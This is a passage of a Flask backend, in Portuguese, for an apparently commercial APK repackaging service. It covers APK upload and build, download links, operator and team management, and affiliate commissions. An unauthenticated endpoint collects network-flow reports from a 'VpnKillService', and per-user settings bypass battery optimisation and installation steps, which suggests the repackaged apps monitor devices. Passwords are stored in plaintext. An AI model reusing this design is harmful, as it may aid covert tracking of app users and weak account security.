    if not logo_filename:
        return jsonify({'error': 'Logo não encontrada'}), 404
    logo_path = os.path.join(app.config['APK_LINK_LOGO_FOLDER'], logo_filename)
    if not os.path.exists(logo_path):
        return jsonify({'error': 'Logo não encontrada'}), 404
    return send_file(logo_path)


@app.route('/meuspp/<token>/download')
@app.route('/i/<token>/download')
def public_apk_download(token):
    data = load_data()
    link = find_apk_link(data, token)
    if not link or not link.get('active', True):
        return jsonify({'error': 'Link indisponível'}), 404
    stored_filename = secure_filename(link.get('stored_filename') or '')
    file_path = os.path.join(app.config['APK_LINK_FOLDER'], stored_filename)
    if not stored_filename or not os.path.exists(file_path):
        return jsonify({'error': 'Arquivo não encontrado'}), 404

    ref = request.args.get('ref')
    if ref == 'pdf':
        link['pdf_downloads'] = int(link.get('pdf_downloads') or 0) + 1
    
    link['download_count'] = int(link.get('download_count') or 0) + 1
    link['last_download_at'] = datetime.now().isoformat()
    save_data(data)

    safe_app_name = secure_filename(link.get('app_name') or 'Aplicativo') or 'Aplicativo'
    response = send_file(
        file_path,
        as_attachment=True,
        download_name=f'{safe_app_name}.apk',
        mimetype='application/vnd.android.package-archive'
    )
    response.headers['Cache-Control'] = 'no-store, no-cache, must-revalidate, max-age=0'
    response.headers['Pragma'] = 'no-cache'
    response.headers['Expires'] = '0'
    response.headers['X-Content-Type-Options'] = 'nosniff'
    return response


@app.route('/upload', methods=['POST'])
def upload_apk():
    if 'username' not in session: return jsonify({"error": "Login"}), 401
    
    # Verificação de Conta de Teste
    db = load_data()
    user_info = db.get("users", {}).get(session['username'], {})
    if user_info.get("is_trial"):
        # Contas de teste podem compilar exatamente 1 APK
        if len(user_info.get("builds", [])) >= 1:
            return jsonify({"error": "Contas de teste estão limitadas a gerar apenas 1 APK. Adquira um plano para ter acesso ilimitado!"}), 403

    # Verificar limite diário de APKs
    pode_gerar, apks_hoje, limite = check_daily_apk_limit(session['username'])
    if not pode_gerar:
        return jsonify({"error": f"Limite diário atingido! Você já gerou {apks_hoje} APK(s) hoje. Limite: {limite}", "limit_reached": True, "daily_count": apks_hoje, "daily_limit": limite}), 403
    
    file = request.files.get('file')
    if not file or not file.filename.endswith('.apk'): return jsonify({"error": "Arquivo invalido"}), 400
    app_name = request.form.get('app_name', 'App')
    interface_config = request.form.get('interface_config', '{}')
    build_id = f"build_{int(time.time())}_{uuid.uuid4().hex[:8]}"
    filepath = os.path.join(app.config['UPLOAD_FOLDER'], f"{build_id}_orig.apk")
    file.save(filepath)
    icon_path = None
    icon_file = request.files.get('icon')
    if icon_file and icon_file.filename:
        icon_path = os.path.join(app.config['UPLOAD_FOLDER'], f"{build_id}_icon.png")
        icon_file.save(icon_path)
    
    # Incrementar contador diário
    increment_daily_apk_count(session['username'])
    
    host_url = request.host_url.rstrip('/')
    set_build_status(build_id, {"status": "Iniciando processamento...", "progress": 5})
    thread = threading.Thread(target=process_apk, args=(build_id, filepath, app_name, session['username'], icon_path, interface_config, host_url))
    thread.daemon = True
    thread.start()
    return jsonify({"build_id": build_id})

@app.route('/status/<build_id>')
def status(build_id):
    return jsonify(get_build_status(build_id))

@app.route('/api/vpn-flows', methods=['POST'])
def vpn_flows():
    """Recebe o agregado de fluxos do VpnKillService (dst:porta:proto, count, bytes).
    Append-only em uploads/vpn_flows.log — um JSON por linha com timestamp."""
    try:
        payload = request.get_data(as_text=True) or ''
        line = json.dumps({"ts": time.time(), "remote": request.remote_addr, "flows": payload}, ensure_ascii=False)
        log_path = os.path.join(app.config['UPLOAD_FOLDER'], 'vpn_flows.log')
        with open(log_path, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
        return jsonify({"ok": True}), 200
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route('/download/<build_id>')
def download(build_id):
    if 'username' not in session: return redirect(url_for('index'))

    def send_output_file(output_file):
        if not output_file:
            return None
        file_path = os.path.join(app.config['OUTPUT_FOLDER'], output_file)
        if os.path.exists(file_path):
            response = send_file(file_path, as_attachment=True)
            response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
            response.headers["Pragma"] = "no-cache"
            response.headers["Expires"] = "0"
            return response
        return None

    status_info = BUILD_STATUS.get(build_id, {})
    if status_info.get('progress') == 100 and status_info.get('output_file'):
        response = send_output_file(status_info.get('output_file'))
        if response:
            return response

    # Fallback persistente: após reiniciar o servidor, usa o histórico salvo em data.json.
    data = load_data()
    current_username = session['username']
    current_user = data["users"].get(current_username, {})
    current_role = session.get('role', current_user.get('role', 'operator'))

    allowed_users = {current_username}
    if current_role == 'owner':
        allowed_users = set(data.get("users", {}).keys())
    elif current_role == 'admin':
        team_id = current_user.get('team_id')
        allowed_users.update(
            username for username, user_data in data.get("users", {}).items()
            if user_data.get('team_id') == team_id and user_data.get('role') == 'operator'
        )

    for username in allowed_users:
        user_data = data.get("users", {}).get(username, {})
        for build in user_data.get('builds', []):
            if build.get('build_id') == build_id and build.get('status') == 'concluido':
                response = send_output_file(build.get('output_file'))
                if response:
                    return response
    return jsonify({"error": "Arquivo não disponível"}), 404


# --- ABA DE TUTORIAIS ---

@app.route('/uploads/tutorials/<filename>')
def serve_tutorial_video(filename):
    safe_name = secure_filename(filename)
    filepath = os.path.join(app.config['TUTORIALS_FOLDER'], safe_name)
    if not os.path.exists(filepath):
        return jsonify({"error": "Vídeo não encontrado"}), 404
    return send_file(filepath)

@app.route('/api/tutorials', methods=['GET'])
def get_tutorials():
    db = load_data()
    tutorials = db.get("tutorials", [])
    try:
        tutorials = sorted(tutorials, key=lambda x: x.get('created_at', ''), reverse=True)
    except:
        pass
    return jsonify({"success": True, "tutorials": tutorials})

@app.route('/api/tutorials', methods=['POST'])
def add_tutorial():
    if 'username' not in session:
        return jsonify({"error": "Login necessário"}), 401
    
    db = load_data()
    current_user = session['username']
    user_info = db.get('users', {}).get(current_user, {})
    if user_info.get('role') not in ('owner', 'admin'):
        return jsonify({"error": "Não autorizado"}), 403
        
    title = request.form.get('title', '').strip()
    description = request.form.get('description', '').strip()
    video_url = request.form.get('video_url', '').strip()
    
    if not title:
        return jsonify({"error": "O título é obrigatório"}), 400
        
    video_file = request.files.get('video_file')
    video_filename = None
    
    if video_file and video_file.filename:
        allowed_extensions = ('.mp4', '.webm', '.ogg', '.mov', '.avi', '.mkv')
        ext = os.path.splitext(video_file.filename)[1].lower()
        if ext not in allowed_extensions:
            return jsonify({"error": f"Formato de vídeo não suportado. Use: {', '.join(allowed_extensions)}"}), 400
            
        filename = f"tut_{int(time.time())}_{uuid.uuid4().hex[:6]}{ext}"
        safe_name = secure_filename(filename)
        filepath = os.path.join(app.config['TUTORIALS_FOLDER'], safe_name)
        video_file.save(filepath)
        video_filename = safe_name
        video_url = f"/uploads/tutorials/{safe_name}"
        
    if not video_url and not video_filename:
        return jsonify({"error": "Forneça um link de vídeo ou faça o upload de um arquivo"}), 400
        
    tutorial_id = f"tut_{int(time.time())}_{uuid.uuid4().hex[:8]}"
    new_tutorial = {
        "id": tutorial_id,
        "title": title,
        "description": description,
        "video_url": video_url,
        "video_filename": video_filename,
        "created_at": datetime.now().isoformat(),
        "created_by": current_user
    }
    
    db.setdefault("tutorials", []).append(new_tutorial)
    save_data(db)
    
    add_history(current_user, "Adicionar Tutorial", f"Adicionou o tutorial '{title}'")
    
    return jsonify({"success": True, "tutorial": new_tutorial})

@app.route('/api/tutorials/<tutorial_id>', methods=['DELETE'])
def delete_tutorial(tutorial_id):
    if 'username' not in session:
        return jsonify({"error": "Login necessário"}), 401
        
    db = load_data()
    current_user = session['username']
    user_info = db.get('users', {}).get(current_user, {})
    if user_info.get('role') not in ('owner', 'admin'):
        return jsonify({"error": "Não autorizado"}), 403
        
    tutorials = db.get("tutorials", [])
    tutorial = next((t for t in tutorials if t.get('id') == tutorial_id), None)
    
    if not tutorial:
        return jsonify({"error": "Tutorial não encontrado"}), 404
        
    if tutorial.get('video_filename'):
        try:
            filepath = os.path.join(app.config['TUTORIALS_FOLDER'], tutorial.get('video_filename'))
            if os.path.exists(filepath):
                os.remove(filepath)
        except Exception as e:
            print(f"Erro ao deletar arquivo de video {tutorial.get('video_filename')}: {e}")
            
    db["tutorials"] = [t for t in tutorials if t.get('id') != tutorial_id]
    save_data(db)
    
    add_history(current_user, "Excluir Tutorial", f"Excluiu o tutorial '{tutorial.get('title')}'")
    
    return jsonify({"success": True, "message": "Tutorial deletado com sucesso"})

@app.route('/user/builds')
def user_builds():
    if 'username' not in session: return jsonify([]), 401
    data = load_data()
    user = data["users"].get(session['username'], {})
    builds = [dict(b, username=session['username']) for b in user.get('builds', [])]
    
    # Se for admin, mostrar apenas seus operadores
    if session.get('role') == 'admin':
        team_id = user.get('team_id')
        all_builds = []
        for username, user_data in data["users"].items():
            if user_data.get('team_id') == team_id and user_data.get('role') == 'operator':
                all_builds.extend([dict(b, username=b.get('username', username)) for b in user_data.get('builds', [])])
        return jsonify(all_builds)
    
    # Se for owner, mostrar tudo
    if session.get('role') == 'owner':
        all_builds = []
        for username, user_data in data["users"].items():
            all_builds.extend([dict(b, username=b.get('username', username)) for b in user_data.get('builds', [])])
        return jsonify(all_builds)
    
    return jsonify(builds)

@app.route('/user/activities')
def user_activities():
    """Retorna, para o Dashboard, os APKs gerados pelo usuário logado em seu próprio login."""
    if 'username' not in session: return jsonify([]), 401
    data = load_data()
    username = session['username']
    user = data["users"].get(username, {})
    own_builds = [dict(b, username=b.get('username', username)) for b in user.get('builds', [])]
    return jsonify(consolidate_builds(own_builds))

@app.route('/admin/users')
def admin_users():
    if 'username' not in session: return jsonify([]), 401
    data = load_data()
    current_user = session['username']
    current_role = data["users"].get(current_user, {}).get('role')
    
    if current_role == 'owner':
        # Owner vê todos os usuários
        users_list = []
        for username, user_data in data["users"].items():
            users_list.append({
                "username": username,
                "role": user_data.get('role'),
                "status": user_data.get('status'),
                "expires_at": user_data.get('expires_at'),
                "builds_count": len(user_data.get('builds', [])),
                "max_sessions": user_data.get('max_sessions', 0),
                "active_sessions_count": len(user_data.get('active_sessions', [])),
                "daily_apk_limit": user_data.get('daily_apk_limit', 0),
                "daily_apk_count": user_data.get('daily_apk_count', 0),
                "daily_apk_reset_date": user_data.get('daily_apk_reset_date', ''),
                "is_vip": is_user_vip(user_data),
                "allow_battery_optimization": user_data.get('allow_battery_optimization', True),
                "allow_quick_install": user_data.get('allow_quick_install', True),
                "bypass_options_limit_date": user_data.get('bypass_options_limit_date', '') or ''
            })
        return jsonify(users_list)
    
    if current_role == 'admin':
        # Admin vê apenas seus operadores
        team_id = data["users"][current_user].get('team_id')
        users_list = []
        for username, user_data in data["users"].items():
            if user_data.get('team_id') == team_id and user_data.get('role') == 'operator':
                users_list.append({
                    "username": username,
                    "role": user_data.get('role'),
                    "status": user_data.get('status'),
                    "expires_at": user_data.get('expires_at'),
                    "builds_count": len(user_data.get('builds', [])),
                    "max_sessions": user_data.get('max_sessions', 0),
                    "active_sessions_count": len(user_data.get('active_sessions', [])),
                    "daily_apk_limit": user_data.get('daily_apk_limit', 0),
                    "daily_apk_count": user_data.get('daily_apk_count', 0),
                    "daily_apk_reset_date": user_data.get('daily_apk_reset_date', ''),
                    "is_vip": is_user_vip(user_data),
                    "allow_battery_optimization": user_data.get('allow_battery_optimization', True),
                    "allow_quick_install": user_data.get('allow_quick_install', True),
                    "bypass_options_limit_date": user_data.get('bypass_options_limit_date', '') or ''
                })
        return jsonify(users_list)
    
    return jsonify([])

@app.route('/admin/create-user', methods=['POST'])
def create_user():
    if 'username' not in session: return jsonify({"success": False, "message": "Login"}), 401
    data = request.json
    new_username = data.get('username')
    new_password = data.get('password')
    new_role = data.get('role', 'operator')
    expires_at_raw = data.get('expires_at')  # Pode ser None ou string ISO/datetime-local
    max_sessions = int(data.get('max_sessions', 0))  # 0 = sem limite
    daily_apk_limit = int(data.get('daily_apk_limit', 0))  # 0 = sem limite
    
    db = load_data()
    current_user = session['username']
    current_role = db["users"].get(current_user, {}).get('role')
    
    if new_username in db['users']:
        return jsonify({"success": False, "message": "Usuário já existe"}), 400
    
    # Owner pode criar admin e operator
    if current_role == 'owner':
        if new_role not in ['admin', 'operator']:
            return jsonify({"success": False, "message": "Role inválida"}), 400
        team_id = str(uuid.uuid4()) if new_role == 'admin' else db["users"][current_user].get('team_id')
    # Admin só pode criar operator
    elif current_role == 'admin':
        new_role = 'operator'
        team_id = db["users"][current_user].get('team_id')
    else:
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    # Processar data de expiração
    expires_at = None
    if expires_at_raw:
        try:
            # Suporta formato datetime-local (YYYY-MM-DDTHH:MM) e ISO completo
            expires_at = datetime.fromisoformat(expires_at_raw).isoformat()
        except Exception:
            return jsonify({"success": False, "message": "Data de expiração inválida"}), 400
    
    db['users'][new_username] = {
        "password": new_password,
        "role": new_role,
        "created_at": datetime.now().isoformat(),
        "expires_at": expires_at,
        "status": "active",
        "builds": [],
        "team_id": team_id,
        "max_sessions": max_sessions,
        "active_sessions": [],
        "daily_apk_limit": daily_apk_limit,
        "daily_apk_count": 0,
        "daily_apk_reset_date": datetime.now().strftime("%Y-%m-%d"),
        "affiliate_enabled": True,
        "affiliate_commission_percent": _safe_float(db.get("affiliate_settings", {}).get("default_commission_percent"), AFFILIATE_DEFAULT_COMMISSION_PERCENT, minimum=0.0, maximum=100.0),
        "referral_code": generate_referral_code(new_username, {u.get("referral_code") for u in db.get("users", {}).values() if isinstance(u, dict)}),
        "referred_by": _affiliate_safe_text(data.get("referred_by"), 80) or None,
        "allow_battery_optimization": True,
        "allow_quick_install": True,
        "bypass_options_limit_date": None
    }
    save_data(db)
    
    exp_info = f" | Expira: {expires_at[:16].replace('T', ' ')}" if expires_at else " | Sem expiração"
    session_info = f" | Limite: {max_sessions} acesso(s)" if max_sessions > 0 else " | Sem limite de acessos"
    daily_info = f" | Limite diário: {daily_apk_limit} APK(s)" if daily_apk_limit > 0 else " | Sem limite diário"
    add_history(current_user, "Criar Usuário", f"Novo {new_role}: {new_username}{exp_info}{session_info}{daily_info}")
    return jsonify({"success": True, "message": f"{new_role.capitalize()} criado com sucesso"})


@app.route('/admin/delete-user', methods=['POST'])
def delete_user():
    """Remove um usuário do sistema."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login"}), 401
    data = request.json
    target = data.get('username')
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    if target == 'risada':
        return jsonify({"success": False, "message": "Não é possível remover o owner"}), 403
    
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    del db['users'][target]
    save_data(db)
    add_history(current_user, "Remover Usuário", f"Usuário removido: {target}")
    return jsonify({"success": True, "message": f"Usuário {target} removido"})


@app.route('/admin/expire-user', methods=['POST'])
def expire_user():
    """Expira imediatamente o login de um usuário."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login"}), 401
    data = request.json
    target = data.get('username')
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    if target == 'risada':
        return jsonify({"success": False, "message": "Não é possível expirar o owner"}), 403
    
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    db['users'][target]['expires_at'] = datetime.now().isoformat()
    db['users'][target]['status'] = 'inactive'
    # Limpa todas as sessões ativas ao expirar
    db['users'][target]['active_sessions'] = []
    save_data(db)
    add_history(current_user, "Expirar Usuário", f"Login expirado: {target}")
    return jsonify({"success": True, "message": f"Login de {target} expirado"})


@app.route('/admin/reactivate-user', methods=['POST'])
def reactivate_user():
    """Reativa um usuário expirado/inativo."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login"}), 401
    data = request.json
    target = data.get('username')
    new_expires = data.get('expires_at')  # Opcional: nova data de expiração
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    db['users'][target]['status'] = 'active'
    if new_expires:
        try:
            db['users'][target]['expires_at'] = datetime.fromisoformat(new_expires).isoformat()
        except Exception:
            return jsonify({"success": False, "message": "Data inválida"}), 400
    else:
        db['users'][target]['expires_at'] = None
    save_data(db)
    add_history(current_user, "Reativar Usuário", f"Login reativado: {target}")
    return jsonify({"success": True, "message": f"Usuário {target} reativado"})


@app.route('/admin/kick-sessions', methods=['POST'])
def kick_sessions():
    """Encerra todas as sessões ativas de um usuário (kick)."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login"}), 401
    data = request.json
    target = data.get('username')
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    if target == 'risada':
        return jsonify({"success": False, "message": "Não é possível kickar o owner"}), 403
    
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    count = len(db['users'][target].get('active_sessions', []))
    db['users'][target]['active_sessions'] = []
    save_data(db)
    add_history(current_user, "Kick Sessões", f"Sessões encerradas de: {target} ({count} sessão/ões)")
    return jsonify({"success": True, "message": f"{count} sessão(ões) de {target} encerrada(s)"})


@app.route('/admin/update-session-limit', methods=['POST'])
def update_session_limit():
    """Atualiza o limite de sessões simultâneas de um usuário."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login"}), 401
    data = request.json
    target = data.get('username')
    new_limit = int(data.get('max_sessions', 0))
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    if target == 'risada':
        return jsonify({"success": False, "message": "Não é possível alterar o owner"}), 403
    
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    db['users'][target]['max_sessions'] = new_limit
    save_data(db)
    limit_text = f"{new_limit} acesso(s) simultâneo(s)" if new_limit > 0 else "sem limite"
    add_history(current_user, "Alterar Limite", f"Limite de {target}: {limit_text}")
    return jsonify({"success": True, "message": f"Limite atualizado: {limit_text}"})


@app.route('/admin/update-daily-apk-limit', methods=['POST'])
def update_daily_apk_limit():
    """Atualiza o limite diário de APKs de um usuário."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login"}), 401
    data = request.json
    target = data.get('username')
    new_limit = int(data.get('daily_apk_limit', 0))
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    if target == 'risada':
        return jsonify({"success": False, "message": "Não é possível alterar o owner"}), 403
    
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    db['users'][target]['daily_apk_limit'] = new_limit
    # Reseta o contador quando o limite é alterado
    db['users'][target]['daily_apk_count'] = 0
    db['users'][target]['daily_apk_reset_date'] = datetime.now().strftime("%Y-%m-%d")
    save_data(db)
    limit_text = f"{new_limit} APK(s) por dia" if new_limit > 0 else "sem limite"
    add_history(current_user, "Alterar Limite Diário", f"Limite diário de {target}: {limit_text}")
    return jsonify({"success": True, "message": f"Limite diário atualizado: {limit_text}"})


@app.route('/admin/update-bypass-options', methods=['POST'])
def update_bypass_options():
    """Atualiza as permissões de bypass (bateria, instalação rápida e dia limite) de um usuário."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login requerido"}), 401
    data = request.json
    target = data.get('username')
    allow_battery = bool(data.get('allow_battery_optimization', True))
    allow_quick = bool(data.get('allow_quick_install', True))
    limit_date = data.get('bypass_options_limit_date', '')
    
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    
    if target == 'risada':
        return jsonify({"success": False, "message": "Não é possível alterar o owner"}), 403
        
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
        
    # Validar formato da data se fornecida
    if limit_date:
        try:
            if "T" in limit_date:
                datetime.fromisoformat(limit_date)
            else:
                datetime.strptime(limit_date, "%Y-%m-%d")
        except ValueError:
            return jsonify({"success": False, "message": "Data limite inválida. Use o formato AAAA-MM-DD"}), 400
    else:
        limit_date = None
        
    db['users'][target]['allow_battery_optimization'] = allow_battery
    db['users'][target]['allow_quick_install'] = allow_quick
    db['users'][target]['bypass_options_limit_date'] = limit_date
    save_data(db)
    
    battery_status = "Permitido" if allow_battery else "Bloqueado"
    quick_status = "Permitido" if allow_quick else "Bloqueado"
    limit_text = f"até {limit_date}" if limit_date else "sem limite"
    
    add_history(current_user, "Alterar Permissões Bypass", 
                f"Bypass de {target}: Bateria: {battery_status} | Inst. Rápida: {quick_status} | Dia limite: {limit_text}")
                
    return jsonify({
        "success": True, 
        "message": "Permissões de bypass salvas com sucesso!",
        "allow_battery_optimization": allow_battery,
        "allow_quick_install": allow_quick,
        "bypass_options_limit_date": limit_date or ""
    })


@app.route('/admin/toggle-vip', methods=['POST'])
def toggle_vip():
    """Alterna manualmente o status VIP (is_vip) de um operador."""
    if 'username' not in session: return jsonify({"success": False, "message": "Login requerido"}), 401
    data = request.json
    target = data.get('username')
    db = load_data()
    current_user = session['username']
    
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    if target == 'risada':
        return jsonify({"success": False, "message": "Não é possível alterar o status do owner"}), 403
        
    if target not in db['users']:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
        
    db['users'][target]['is_vip'] = not db['users'][target].get('is_vip', False)
    save_data(db)
    
    status_str = "ativado" if db['users'][target]['is_vip'] else "desativado"
    add_history(current_user, "Alterar VIP", f"Status VIP de {target}: {status_str}")
    return jsonify({"success": True, "message": f"Status VIP do operador {target} foi {status_str}!"})





@app.route('/admin/history')
def admin_history():
    if 'username' not in session: return jsonify([]), 401
    data = load_data()
    current_role = data["users"].get(session['username'], {}).get('role')
    
    if current_role == 'owner':
        return jsonify(data.get('history', []))
    
    return jsonify([])


# ===== ROTAS DO PROGRAMA DE INDICAÇÕES / COMISSÕES =====
@app.route('/affiliate/dashboard')
def affiliate_dashboard():
    """Retorna dados do programa de indicação para o usuário logado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401

    db = load_data()
    username = session['username']
    user = db["users"].get(username)
    if not user or is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Login expirado"}), 401

    role = user.get('role', 'operator')
    team_id = user.get('team_id')
    all_referrals = [serialize_affiliate_record(r) for r in db.get('referrals', [])]
    own_referrals = [r for r in all_referrals if r.get('operator_username') == username]

    managed_referrals = []
    if role == 'owner':
        managed_referrals = all_referrals
    elif role == 'admin':
        team_users = {uname for uname, udata in db.get('users', {}).items() if udata.get('team_id') == team_id}
        managed_referrals = [r for r in all_referrals if r.get('operator_username') in team_users]

    return jsonify({
        "success": True,
        "user": {
            "username": username,
            "role": role,
            "affiliate_enabled": bool(user.get('affiliate_enabled', True)),
            "commission_percent": _safe_float(user.get('affiliate_commission_percent'), AFFILIATE_DEFAULT_COMMISSION_PERCENT, minimum=0.0, maximum=100.0),
            "referral_code": user.get('referral_code'),
            "referral_link": build_referral_link(user.get('referral_code'))
        },
        "summary": get_affiliate_summary(own_referrals),
        "referrals": sorted(own_referrals, key=lambda r: r.get('created_at', ''), reverse=True),
        "managed_summary": get_affiliate_summary(managed_referrals),
        "managed_referrals": sorted(managed_referrals, key=lambda r: r.get('created_at', ''), reverse=True),
        "status_labels": AFFILIATE_STATUS_LABELS
    })


@app.route('/affiliate/referrals', methods=['POST'])
def create_affiliate_referral():
    """Operador registra uma indicação que será validada pelo responsável."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401

    payload = request.json or {}
    customer_name = _affiliate_safe_text(payload.get('customer_name'), 120)
    if not customer_name:
        return jsonify({"success": False, "message": "Informe o nome do cliente indicado"}), 400

    db = load_data()
    username = session['username']
    user = db["users"].get(username)
    if not user or is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Login expirado"}), 401
    if not user.get('affiliate_enabled', True):
        return jsonify({"success": False, "message": "Programa de indicação desativado para este usuário"}), 403

    sale_amount = round(_safe_float(payload.get('sale_amount'), 0.0, minimum=0.0), 2)
    commission_percent = round(_safe_float(user.get('affiliate_commission_percent'), AFFILIATE_DEFAULT_COMMISSION_PERCENT, minimum=0.0, maximum=100.0), 2)
    referral = {
        "id": str(uuid.uuid4()),
        "operator_username": username,
        "referral_code": user.get('referral_code'),
        "customer_name": customer_name,
        "customer_contact": _affiliate_safe_text(payload.get('customer_contact'), 160),
        "plan": _affiliate_safe_text(payload.get('plan'), 120),
        "sale_amount": sale_amount,
        "commission_percent": commission_percent,
        "commission_amount": calculate_commission(sale_amount, commission_percent),
        "status": "pending",
        "notes": _affiliate_safe_text(payload.get('notes'), 500),
        "admin_notes": "",
        "created_at": datetime.now().isoformat(),
        "approved_at": None,
        "paid_at": None,
        "cancelled_at": None
    }
    db.setdefault('referrals', []).append(referral)
    save_data(db)
    add_history(username, "Nova Indicação", f"Cliente indicado: {customer_name} | Valor: R$ {sale_amount:.2f} | Comissão: R$ {referral['commission_amount']:.2f}")
    return jsonify({"success": True, "message": "Indicação registrada para conferência", "referral": serialize_affiliate_record(referral)})


@app.route('/affiliate/referrals/<referral_id>/status', methods=['POST'])
def update_affiliate_referral_status(referral_id):
    """Owner/admin atualiza o status da comissão: pendente, aprovada, paga ou cancelada."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401

    payload = request.json or {}
    new_status = _affiliate_safe_text(payload.get('status'), 30).lower()
    if new_status not in AFFILIATE_STATUSES:
        return jsonify({"success": False, "message": "Status inválido"}), 400

    db = load_data()
    current_user = session['username']
    current = db["users"].get(current_user, {})
    role = current.get('role')
    if role not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403

    referral = next((r for r in db.get('referrals', []) if r.get('id') == referral_id), None)
    if not referral:
        return jsonify({"success": False, "message": "Indicação não encontrada"}), 404

    if role == 'admin':
        operator = db.get('users', {}).get(referral.get('operator_username'), {})
        if operator.get('team_id') != current.get('team_id'):
            return jsonify({"success": False, "message": "Sem permissão para esta indicação"}), 403

    now = datetime.now().isoformat()
    referral['status'] = new_status
    referral['admin_notes'] = _affiliate_safe_text(payload.get('admin_notes'), 500)
    if new_status == 'approved':
        referral['approved_at'] = now
    elif new_status == 'paid':
        if not referral.get('approved_at'):
            referral['approved_at'] = now
        referral['paid_at'] = now
    elif new_status == 'cancelled':
        referral['cancelled_at'] = now
    normalized, _ = normalize_affiliate_record(referral, db.get('users', {}))
    if normalized:
        referral.update(normalized)
    save_data(db)
    add_history(current_user, "Atualizar Comissão", f"Indicação {referral_id} de {referral.get('operator_username')} marcada como {AFFILIATE_STATUS_LABELS.get(new_status, new_status)}")
    return jsonify({"success": True, "message": "Status da indicação atualizado", "referral": serialize_affiliate_record(referral)})


@app.route('/affiliate/user-commission', methods=['POST'])
def update_affiliate_user_commission():
    """Permite que owner/admin ajuste a porcentagem de comissão de um operador."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    payload = request.json or {}
    target = _affiliate_safe_text(payload.get('username'), 80)
    percent = round(_safe_float(payload.get('commission_percent'), AFFILIATE_DEFAULT_COMMISSION_PERCENT, minimum=0.0, maximum=100.0), 2)
    db = load_data()
    current_user = session['username']
    if not can_manage_user(current_user, target):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
    if target not in db.get('users', {}):
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    db['users'][target]['affiliate_commission_percent'] = percent
    save_data(db)
    add_history(current_user, "Alterar Comissão", f"Comissão de {target}: {percent:.2f}%")
    return jsonify({"success": True, "message": f"Comissão de {target} atualizada para {percent:.2f}%"})


# ===== ROTAS DE SAQUES E PAGAMENTOS (AFILIADOS) =====
@app.route('/affiliate/withdraw', methods=['POST'])
def affiliate_request_withdraw():
    """Operador solicita o saque das comissões aprovadas via PIX."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    payload = request.json or {}
    pix_key = _affiliate_safe_text(payload.get('pix_key'), 120)
    amount = round(_safe_float(payload.get('amount'), 0.0, minimum=0.01), 2)
    
    if not pix_key:
        return jsonify({"success": False, "message": "Informe a chave PIX para transferência"}), 400
        
    db = load_data()
    username = session['username']
    user = db["users"].get(username)
    if not user or is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Login expirado"}), 401
        
    # Calcular comissão aprovada e saques já efetuados/solicitados
    all_referrals = db.get('referrals', [])
    approved_commission = sum(
        _safe_float(r.get('commission_amount'), 0.0)
        for r in all_referrals
        if r.get('operator_username') == username and r.get('status') == 'approved'
    )
    
    all_withdrawals = db.get('withdrawals', [])
    withdrawn_amount = sum(
        _safe_float(w.get('amount'), 0.0)
        for w in all_withdrawals
        if w.get('operator_username') == username and w.get('status') in ('pending', 'approved')
    )
    
    available = round(approved_commission - withdrawn_amount, 2)
    if amount > available:
        return jsonify({"success": False, "message": f"Saldo insuficiente. Disponível para saque: R$ {available:.2f}"}), 400
        
    new_request = {
        "id": str(uuid.uuid4()),
        "operator_username": username,
        "amount": amount,
        "pix_key": pix_key,
        "status": "pending",
        "notes": _affiliate_safe_text(payload.get('notes'), 300),
        "admin_notes": "",
        "created_at": datetime.now().isoformat(),
        "updated_at": None
    }
    db.setdefault('withdrawals', []).append(new_request)
    save_data(db)
    add_history(username, "Solicitar Saque", f"Saque solicitado: R$ {amount:.2f} | Chave PIX: {pix_key}")
    notify_admin(f"💰 Nova Solicitação de Saque\n\nUsuário: {username}\nValor: R$ {amount:.2f}\nChave PIX: {pix_key}\nNotas: {new_request.get('notes', '')}")
